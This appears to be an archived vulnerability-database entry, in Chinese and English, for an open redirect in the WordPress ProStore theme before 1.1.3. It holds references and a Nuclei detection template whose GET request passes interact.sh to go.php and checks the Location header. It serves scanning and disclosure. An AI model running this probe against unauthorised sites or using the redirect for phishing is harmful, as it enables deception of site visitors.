---
title: 'wp-prostore-open-redirect: WordPress ProStore <1.1.3 - Open Redirect'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress ProStore
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-prostore-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/JMPUgI2ksW0gkkUnwB6oVxjwQCOKOXyPWwsVpyGP24BHi7UOSGwzdLUqSk0IrVAOXGxEL7bDWvxjs1q2nUXVRsUIOeKdWO6aOXYrNbabmhcNx6Jm
references:
- https://wpscan.com/vulnerability/2e0f8b7f-96eb-443c-a553-550e42ec67dc/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/prostore/prostore-113-open-redirect
- https://cxsecurity.com/issue/WLB-2020030136
- https://s4e.io/tools/wordpress-prostore-open-redirect-scanner
- https://really-simple-ssl.com/component/prostore/
- https://github.com/Akokonunes/Private-Nuclei-Templates/blob/main/prostore-open-redirect.yaml
- https://seguridadwp.es/vulnerabilidades-wp/2014/05/prostore-prostore-1-1-3-open-redirect-067d2c2f
---

# wp-prostore-open-redirect: WordPress ProStore <1.1.3 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JMPUgI2ksW0gkkUnwB6oVxjwQCOKOXyPWwsVpyGP24BHi7UOSGwzdLUqSk0IrVAOXGxEL7bDWvxjs1q2nUXVRsUIOeKdWO6aOXYrNbabmhcNx6Jm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress ProStore
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress ProStore theme before 1.1.3 contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: wp-prostore-open-redirect

info:
  name: WordPress ProStore <1.1.3 - Open Redirect
  author: 0x_Akoko
  severity: low
  description: WordPress ProStore theme before 1.1.3 contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://wpscan.com/vulnerability/2e0f8b7f-96eb-443c-a553-550e42ec67dc
  metadata:
    max-request: 1
  tags: wordpress,wp-theme,redirect,wpscan,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/prostore/go.php?https://interact.sh/"

    matchers:
      - type: regex
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
        part: header
# digest: 4a0a004730450220445da51ea0d421d6d71a565abbcc9e79b43941e5abc10adfed5d3e97e2a45f9a022100a1ba3aff4bdb8a49774ee47668b691fcb3c8542ab092c7459a8664e3c5fb5a8a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-prostore-open-redirect-wordpress-prostore-1-1-3-open-redirect.yaml`](../../pocs/2025/2025_wp-prostore-open-redirect-wordpress-prostore-1-1-3-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-prostore-open-redirect.yaml
- https://wpscan.com/vulnerability/2e0f8b7f-96eb-443c-a553-550e42ec67dc/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/prostore/prostore-113-open-redirect
- https://cxsecurity.com/issue/WLB-2020030136
- https://s4e.io/tools/wordpress-prostore-open-redirect-scanner
- https://really-simple-ssl.com/component/prostore/
- https://github.com/Akokonunes/Private-Nuclei-Templates/blob/main/prostore-open-redirect.yaml
- https://seguridadwp.es/vulnerabilidades-wp/2014/05/prostore-prostore-1-1-3-open-redirect-067d2c2f
